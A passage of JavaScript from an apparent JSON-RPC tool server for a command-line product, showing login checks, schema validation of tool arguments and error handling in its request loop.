      if (READ_TOOLS.includes(tool) || WRITE_TOOLS.includes(tool) || BILLING_TOOLS.includes(tool)) {
        if (!cfg.token) return write(jsonRpcResult(id, errorResult('Not logged in. Run "dcxv login" first.')))
      }
      // The declared inputSchema is otherwise descriptive-only - an agent that violates
      // its own tool's schema (calls get_product with no id, or passes "--url=..." where
      // a product id belongs) would previously reach a real request built from it,
      // rather than failing fast locally. validateArgs also normalizes in place, so pass
      // the SAME object to run() rather than re-reading params.arguments.
      const args = params?.arguments || {}
      const invalid = validateArgs(tool, args)
      if (invalid) return write(jsonRpcResult(id, errorResult(invalid)))
      try {
        return write(jsonRpcResult(id, await tool.run(args, ctx)))
      } catch (e) {
        return write(jsonRpcResult(id, errorResult(e.message || String(e))))
      }
    }
    return write(jsonRpcError(id, -32601, `Method not found: ${method}`))
  }

  for await (const line of io.lines()) {
    if (!line.trim()) continue
    let req
    try {
      req = JSON.parse(line)
    } catch {
      write(jsonRpcError(null, -32700, 'Parse error'))
      continue
    }
    try {
      await handle(req)
    } catch (e) {
      write(jsonRpcError(req?.id ?? null, -32603, e.message || String(e)))
    }
  }
}
